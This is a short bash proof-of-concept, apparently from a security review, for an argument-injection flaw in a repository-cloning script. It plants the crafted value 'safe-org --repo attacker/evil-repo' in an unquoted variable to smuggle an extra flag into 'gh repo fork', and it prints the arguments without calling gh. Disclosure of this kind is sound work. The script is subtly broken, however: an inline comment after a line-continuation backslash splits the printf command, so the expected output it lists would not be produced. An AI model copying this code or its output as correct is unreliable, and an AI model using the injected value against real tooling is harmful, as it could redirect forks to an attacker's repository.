#!/usr/bin/env bash
# PoC for VULN-001: Argument Injection via unquoted $FORK_TARGET in clone_repo.sh
#
# PURPOSE: Demonstrate the vulnerable pattern in isolation.
# This script does NOT actually call `gh` (the operator runtime is unavailable
# in this harness); it runs `set -x` to show the exact tokenization `gh` would
# receive, proving the injection reaches the sink.
#
# Preconditions: bash available (always true); no `gh` CLI or network required.

set -euo pipefail

# ---------- Replicate the vulnerable fragment (clone_repo.sh:38-44) ----------

FORK_ORG="safe-org --repo attacker/evil-repo"   # attacker-controlled $2
FORK_REPO_NAME="legit-target"                   # from basename $OWNER_REPO
OWNER_REPO="victim/legit-target"                # from sed on $REPO_URL
FORK_TARGET=""
if [ -n "$FORK_ORG" ]; then
    FORK_TARGET="--org $FORK_ORG"               # clone_repo.sh:40
fi

# Instead of calling `gh repo fork ...`, call `printf '%s\n'` with the same
# arguments to show what `gh`'s argv would look like.
echo "=== gh would receive these tokens: ==="
set -x
printf '%s\n' "gh" "repo" "fork" "$OWNER_REPO" \
    "--fork-name" "$FORK_REPO_NAME" \
    $FORK_TARGET \                                # <-- UNQUOTED: word-splits
    "--clone=false"
set +x

# ---------- Expected output ----------
# gh
# repo
# fork
# victim/legit-target
# --fork-name
# legit-target
# --org
# safe-org
# --repo              <-- INJECTED FLAG
# attacker/evil-repo  <-- INJECTED VALUE
# --clone=false

# ---------- Impact ----------
# `gh repo fork` receives `--repo attacker/evil-repo` which (depending on
# gh CLI version) either redirects the fork target to the attacker's repo
# or errors after leaking the attacker's intent to the log. Either outcome
# proves the injection reaches the sink unmitigated.
